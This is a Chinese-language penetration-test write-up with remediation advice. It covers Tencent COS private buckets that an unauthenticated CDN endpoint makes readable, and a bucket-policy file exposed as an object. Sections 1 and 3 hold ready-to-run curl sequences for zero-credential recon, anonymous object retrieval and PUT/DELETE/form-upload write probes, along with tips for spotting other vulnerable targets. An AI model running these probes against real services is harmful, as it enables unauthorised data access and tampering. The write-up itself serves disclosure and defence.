# 腾讯云 COS 私有桶经 CDN 匿名读取 + 桶策略文档被当对象公开

## 0. 一句话结论
COS 桶被配成「私有 ACL + CDN 回源」：直连桶域对匿名一律 `403 AccessDenied`，但 CDN 自定义域 `cdn.<域名>/<bucket-prefix>/<key>` 持有回源读取凭据，匿名 GET 任意已知 key 直接 200 返回对象。同时桶根路径 `/<bucket-prefix>/` 被当成一个普通对象（key 恰等于桶名）暴露，返回一份 S3/MinIO 风格桶策略 JSON（Principal `*` + PutObject/DeleteObject 等）。写面在 CDN 与桶直连两路均被拒，因此可用面 = **已知 key 匿名读 + 桶策略文档泄露**。

## 1. 适用面（换目标怎么认）
- 响应头出现 `Server: tencent-cos`、`X-Cache-Lookup`、`X-Cos-Storage-Class`、`Etag` 为 COS 风格 32hex。
- 静态资源域形态：`cdn.<主域>/<bucket-name>-<appid>/<yyyy>/<mm>/<dd>/<32hex>.<ext>`，桶名的 `<bucket>-<appid>` 部分直接出现在 CDN 路径里。
- 桶名来源（零凭据）：
  - 业务初始化接口，如 `/api/v1/productSet/init` 返回 `designers[].icon = https://<bucket>-<appid>.cos.<region>.myqcloud.com/...`；
  - 列表接口返回图片绝对 URL，如 `/api/v1/keyword/page` 的 `picture = https://cdn.<主域>/<bucket-prefix>/...`。
- 同族线索：`cos.<主域>` 这类桶自定义域名，往往与 CDN 域同源。

## 2. 前置条件
- 目标 443 可达；无需任何 Cookie / Token / 云 API 凭据。
- 需要至少一个已知对象 key 或可预测的 key 结构（日期目录 + 32hex 文件名最典型，从前端页面或列表接口直接抄）。
- 执行机挂 HTTP 代理时必须 `curl --noproxy '*'`，否则 CDN 与源站可能被分流，403/200 对照失真。
- 证书不匹配补 `-k`。

## 3. 复现步骤

### 3.1 取桶名与 key（零凭据）
```bash
T=https://<api-host>
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/productSet/init" | grep -oE 'https://[a-z0-9-]+\.cos\.[a-z0-9-]+\.myqcloud\.com[^"]*'
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/keyword/page?pageNum=1&pageSize=5" | grep -oE 'https://cdn\.[^"]+'
```
得到形如：
```
https://<bucket>-<appid>.cos.ap-guangzhou.myqcloud.com/...
https://cdn.<主域>/<bucket-prefix>/2026/11/13/<32hex>.jpg
```

### 3.2 直连桶 vs CDN 对照（核心判据）
```bash
KEY="2026/11/13/<32hex>.jpg"
B="https://<bucket>-<appid>.cos.ap-guangzhou.myqcloud.com"
C="https://cdn.<主域>/<bucket-prefix>"

curl -sk --noproxy '*' -o /dev/null -w 'direct -> %{http_code}\n' "$B/$KEY"
curl -sk --noproxy '*' -D - -o /dev/null "$C/$KEY" | grep -iE 'HTTP/|content-type|content-length|etag|access-control|server|x-cos'
```
判据：直连 403 AccessDenied + CDN 200 且返回真实对象字节 = **私有桶公开读**成立。

本次实测：
```
direct -> 403 AccessDenied
CDN    -> 200  image/jpeg  386952B  ACAO: *  X-Cos-Storage-Class: MAZ_STANDARD
```

### 3.3 桶根：策略文档被当对象暴露
```bash
curl -sk --noproxy '*' -D - "$C/" -o bucket-policy.json
head -c 400 bucket-policy.json; echo
```
本次实测（HTTP 200 / 399B / `Content-Type: application/octet-stream` / `Server: tencent-cos` / `X-Cache-Lookup: Cache Hit` / `Etag: "caff29d6a1903fc8876e65726d3d7b00"` / `Last-Modified: Sat, 09 Aug 2025 02:59:00 GMT`）：
```json
{"Statement":[
 {"Action":["s3:GetBucketLocation","s3:ListBucketMultipartUploads"],"Effect":"Allow","Principal":"*","Resource":"arn:aws:s3:::<bucket-prefix>"},
 {"Action":["s3:AbortMultipartUpload","s3:DeleteObject","s3:ListMultipartUploadParts","s3:PutObject"],"Effect":"Allow","Principal":"*","Resource":"arn:aws:s3:::<bucket-prefix>/*"}
],"Version":"2012-10-17"}
```
四个要点：
1. 这是对象不是 COS 策略 API —— `?policy`、`?versions`、`?location`、`?list-type=2&prefix=` 全部恒定返回同一份 399B JSON；真正的桶子资源应各自不同或 403。
2. key 恰为桶名本身（`key = <bucket-prefix>/`），属于上传时把策略文件误传进桶。
3. 内容是 AWS/MinIO 语法（`arn:aws:s3:::`、`s3:*`），不是腾讯云 CAM 策略语法 —— 说明写策略的那套代码用的是 S3 SDK/MinIO 后端。
4. 该策略在 COS 侧未生效（下面写面全 403），价值在于暴露桶名、ARN、Principal 通配、action 集合、存储类，并指向"上游另有一套 S3/MinIO 对象网关、该桶按策略为公有可写"。

### 3.4 写面双路复核（必须做，别只看策略就下结论）
```bash
U=$(uuidgen)
for base in "$B" "$C"; do
  curl -sk --noproxy '*' -X PUT -H 'Content-Type: text/plain' --data-binary poc -o /dev/null -w "PUT   $base -> %{http_code}\n" "$base/_probe/$U.txt"
  curl -sk --noproxy '*' -o /dev/null -w "GET   after PUT -> %{http_code}\n" "$base/_probe/$U.txt"
  curl -sk --noproxy '*' -X POST -o /dev/null -w "MP    init -> %{http_code}\n" "$base/_probe/$U.txt?uploads"
  curl -sk --noproxy '*' -X DELETE -o /dev/null -w "DEL   -> %{http_code}\n" "$base/_probe/$U.txt"
done
# 另测桶自定义域与表单上传
curl -sk --noproxy '*' -X PUT --data-binary poc -o /dev/null -w 'cos.custom -> %{http_code}\n' "https://cos.<主域>/_probe/$U.txt"
curl -sk --noproxy '*' -X POST -F "key=_probe/$U.txt" -F "file=@/etc/hostname" -o /dev/null -w 'form -> %{http_code}\n' "$C/"
```
本次实测：CDN PUT、`cos.<主域>` PUT、桶原生域 PUT、CDN 与桶域 `POST ?uploads`、DELETE、multipart/form-data 全部 `403 AccessDenied`；PUT 后回读 `404 NoSuchKey`；桶级 `?acl/?cors/?website/?versioning/?lifecycle/?tagging/?location/?max-keys` 全 403。结论：写面不成立，策略仅存在于 S3/MinIO 侧配置。

### 3.5 列表面判定（注意 CDN 会忽略 query）
```bash
for q in "/?max-keys=5" "/?list-type=2&max-keys=5" "/?prefix=&max-keys=5"; do
  curl -sk --noproxy '*' -o /dev/null -w "CDN $q -> %{http_code} %{size_download}\n" "$C$q"
done
```
若各 query 返回**同一字节数/同一内容**，说明 CDN 忽略了查询串并回落到同一个对象或默认文档，不能据此认为"目录可列举"。真正可列举的判据是 body 含 `<ListBucketResult>` 且分页 token 有效（对 COS 还需 `?list-type=2` 未被 CDN 剥离）。

## 4. 判定成立的条件（全中才落 finding）
1. 直连桶域对同一 key 返回 403，CDN 域返回 200 且字节数与 `Content-Type` 是真实对象；
2. CDN 前缀根返回策略/配置 JSON，且多个子资源查询串返回同一份内容（证明是对象）；
3. 写面（PUT / POST ?uploads / DELETE / 表单上传）在 CDN 与桶直连两路均为 403，PUT 后回读 404 —— 证明策略未在 COS 生效；
4. 桶级 `?acl` 等子资源 403，排除"桶本身公开可写"；
5. 至少一个 key 的 `Etag` / `Content-Length` 与页面引用一致，排除 CDN 缓存串味。

## 5. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 直连与 CDN 都 403 | CDN 未对该路径回源，或 key 不存在 | 换一个页面里真实引用的 key；确认 CDN 是否配置了 URL 鉴权（`sign`/`t` 参数） |
| CDN 返回 SPA 首页 / 200 但 content-type 是 text/html | CDN 对该前缀配了 fallback | 换带扩展名的 key，避免以 `/` 结尾 |
| 桶根 200 但只有 0/几十字节乱码 | 命中了占位对象 | 用 `-D -` 看 `Content-Length` 与 `Etag`，换 `HEAD` 复核 |
| PUT 返回 200 但 GET 404 | CDN 吞掉了写请求或落到临时层 | 必须回读；未落盘不算写面成立 |
| `?list-type=2` 恒定同响应 | CDN 忽略 query | 不一以 query 变化判断列举能力，改用分页 token |
| 本机代理下对照失真 | 代理分流 | `--noproxy '*'` |
| 策略 JSON 是腾讯云 CAM 语法但写面 403 | 策略属于 CAM 而桶 ACL 私有 | 结论写"策略文档泄露"，不写"桶可写" |

## 6. 影响面
- 私有桶被 CDN 变相公开：只要 key 可预测或从页面/接口泄露，匿名即可批量拉取对象（图片、附件、导出文件）。
- 策略文档泄露桶名、ARN、Principal 通配、允许 action 集合与存储类，为定位上游 S3/MinIO 网关提供直接线索；一旦找到该网关且策略生效，等价于任意匿名写/覆盖/删除桶内全部对象。
- 暴露后端技术栈（S3 SDK/MinIO 语法）与桶命名规律，便于同账号其他桶横向。

## 7. 修复口径
- CDN 侧对回源路径做鉴权（URL 签名 / Referer+时间戳 / 私有回源鉴权），或直接关闭该桶的 CDN 公开加速。
- 删除桶内误传的策略/配置文件对象（key 等于桶名的那一类），并排查同前缀下的 `*.json`、`policy*`、`config*`。
- 桶 ACL 维持私有，同时收敛 S3/MinIO 侧策略，去掉 `Principal:"*"` 的 PutObject/DeleteObject/AbortMultipartUpload。
- 对象 key 改为不可预测（UUID + 随机前缀），或在应用层下发短时效签名 URL，不把裸 CDN 直链写进页面/接口。